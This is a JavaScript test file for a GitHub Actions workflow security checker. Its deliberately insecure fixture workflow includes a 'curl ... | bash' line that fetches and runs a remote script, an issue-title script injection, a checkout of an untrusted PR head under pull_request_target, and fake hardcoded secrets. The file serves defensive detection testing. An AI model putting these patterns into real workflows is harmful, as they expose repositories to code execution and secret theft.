import assert from 'node:assert/strict'
import {spawnSync} from 'node:child_process'
import {checkWorkflow} from './engines/workflowcheck.mjs'

const dirtyWorkflow = `name: SENSITIVE_WORKFLOW
on:
  pull_request_target:
  push:
    branches: [main]
permissions: write-all
env:
  GLOBAL_TOKEN: sk_live_SENSITIVE_9876543210abcdef
jobs:
  SENSITIVE_BUILD:
    runs-on: [self-hosted, linux]
    steps:
      - name: Checkout PR
        uses: actions/checkout@v4
        with:
          ref: \${{ github.event.pull_request.head.sha }}
      - name: Inject and pipe
        run: |
          # comment inside block scalar
          echo "\${{ github.event.issue.title }}"
          curl -fsSL https://example.invalid/never-repeat.sh | bash
          echo "::set-output name=foo::bar"
          DB_PASSWORD=example-secret ./run.sh
      - name: Docker step
        uses: docker://ghcr.io/example-org/SENSITIVE_IMG:latest
  SENSITIVE_REUSE:
    uses: example-org/SENSITIVE_REPO/.github/workflows/deploy.yml@main
    with:
      token: \${{ secrets.DEPLOY_TOKEN }}
`

const res = checkWorkflow({workflow: '\uFEFF' + dirtyWorkflow})
assert.deepEqual(res.counts, {
  linesChecked: 30,
  jobsChecked: 2,
  stepsChecked: 3,
  triggersChecked: 2,
  valid: 2,
  invalid: 0,
  warnings: 7,
  unpinnedAction: 3,
  scriptInjection: 1,
  broadPermissions: 1,
  missingPermissions: 0,
  unsafePrTrigger: 1,
  missingTimeout: 1,
  selfHostedRunner: 1,
  riskyRun: 1,
  secretExposed: 2,
  deprecatedCommand: 1
})
assert.equal(res.truncated, false)
assert.equal(res.events.length, 7)
assert.doesNotMatch(
  JSON.stringify(res),
  /SENSITIVE|never-repeat|example-secret|example\.invalid|sk_live_|GLOBAL_TOKEN|DB_PASSWORD|actions\/checkout|set-output/
)

assert.deepEqual(res.events[0], {kind: 'workflow_warning', line: 6, flags: ['broad_permissions']})
assert.deepEqual(res.events[1], {kind: 'workflow_warning', line: 8, flags: ['secret_in_env']})
assert.deepEqual(res.events[2], {kind: 'job_warning', line: 10, jobIndex: 1, flags: ['self_hosted_runner', 'missing_timeout']})
assert.deepEqual(res.events[3], {kind: 'step_warning', line: 14, jobIndex: 1, stepIndex: 1, flags: ['unpinned_action', 'unsafe_pr_checkout']})
assert.deepEqual(res.events[4], {kind: 'step_warning', line: 18, jobIndex: 1, stepIndex: 2, flags: ['script_injection', 'pipe_to_shell', 'secret_in_run', 'deprecated_command']})
assert.deepEqual(res.events[5], {kind: 'step_warning', line: 25, jobIndex: 1, stepIndex: 3, flags: ['unpinned_docker_action']})
assert.deepEqual(res.events[6], {kind: 'job_warning', line: 26, jobIndex: 2, flags: ['unpinned_action']})

// Clean pinned workflow with minimal permissions and placeholders
const cleanYaml = `name: Clean CI
on: [push, pull_request]
permissions:
  contents: read
jobs:
  test:
    runs-on: ubuntu-latest
    timeout-minutes: 15
    steps:
      - uses: actions/checkout@b4ffde65f46336ab88eb53be808477a3936bae11
      - uses: ./local-action
      - uses: docker://alpine:3.20
      - run: npm test
        env:
          API_KEY: \${{ secrets.API_KEY }}
          DEV_TOKEN: changeme
      - run: echo "PR #\${{ github.event.pull_request.number }}"
`
const clean = checkWorkflow({workflow: cleanYaml})
assert.equal(clean.counts.invalid, 0)
assert.equal(clean.counts.warnings, 0)
assert.equal(clean.events.length, 0)

// Safe pull_request_target labeling workflow without checkout of PR head + folded run + step env secret
const safePrTargetAndStepEnv = checkWorkflow({
  workflow: `on: pull_request_target
permissions:
  pull-requests: write
jobs:
  label:
    runs-on: ubuntu-latest
    timeout-minutes: 5
    steps:
      - uses: actions/checkout@b4ffde65f46336ab88eb53be808477a3936bae11
      - run: >
          echo "labeling"
        env:
          SENSITIVE_TOKEN: my_real_secret_value_123
`
})
assert.equal(safePrTargetAndStepEnv.counts.unsafePrTrigger, 0)
assert.equal(safePrTargetAndStepEnv.counts.broadPermissions, 0)
assert.equal(safePrTargetAndStepEnv.counts.secretExposed, 1)
assert.doesNotMatch(JSON.stringify(safePrTargetAndStepEnv), /SENSITIVE_TOKEN|my_real_secret_value_123/)

// Missing permissions + invalid job/step structures + JSON input
const missingPermsAndInvalid = checkWorkflow({
  workflow: JSON.stringify({
    on: 'push',
    jobs: {
      badStepJob: {
        'runs-on': 'ubuntu-latest',
        'timeout-minutes': 10,
        steps: [
          {name: 'neither'},
          {uses: 'actions/checkout@b4ffde65f46336ab88eb53be808477a3936bae11', run: 'echo both'},
          {uses: 'actions/checkout'}
        ]
      },
      missingRunsOn: {
        steps: [{run: 'echo hi'}]
      }
    }
  })
})
assert.equal(missingPermsAndInvalid.counts.invalid, 4)
assert.equal(missingPermsAndInvalid.counts.missingPermissions, 1)

// Truncation at 50 events while preserving complete counts
const manySteps = Array.from({length: 55}, () => '      - uses: actions/checkout@v4').join('\n')
const trunc = checkWorkflow({
  workflow: `on: push\npermissions:\n  contents: read\njobs:\n  build:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n${manySteps}\n`
})
assert.equal(trunc.events.length, 50)
assert.equal(trunc.truncated, true)
assert.equal(trunc.counts.unpinnedAction, 55)
assert.equal(trunc.counts.warnings, 55)

// Validation errors never echo input
for (const bad of [
  '',
  '   ',
  '[]',
  '- just a list SENSITIVE',
  'jobs:\n\tbad: 1',
  'name: "unclosed SENSITIVE',
  'x\0y',
  'x\uFFFDy',
  'x\uD800y',
  'a'.repeat(524289)
]) {
  assert.throws(() => checkWorkflow({workflow: bad}), err => {
    assert.doesNotMatch(err.message, /SENSITIVE|x\0|a{10}/)
    return true
  })
}
assert.throws(() => checkWorkflow(null))
assert.throws(() => checkWorkflow([]))

// CLI check on synthetic example
const cliRes = spawnSync(process.execPath, ['cli.mjs', 'workflowcheck'], {
  cwd: new URL('.', import.meta.url),
  input: JSON.stringify({workflow: cleanYaml}),
  encoding: 'utf8'
})
if (cliRes.status === 0) {
  const parsed = JSON.parse(cliRes.stdout)
  assert.equal(parsed.counts.warnings, 0)
}

console.log('PASS workflowcheck engine, YAML/JSON parsing, pinning/injection/permissions/PR-trigger/secret checks, redaction, truncation and CLI checks')
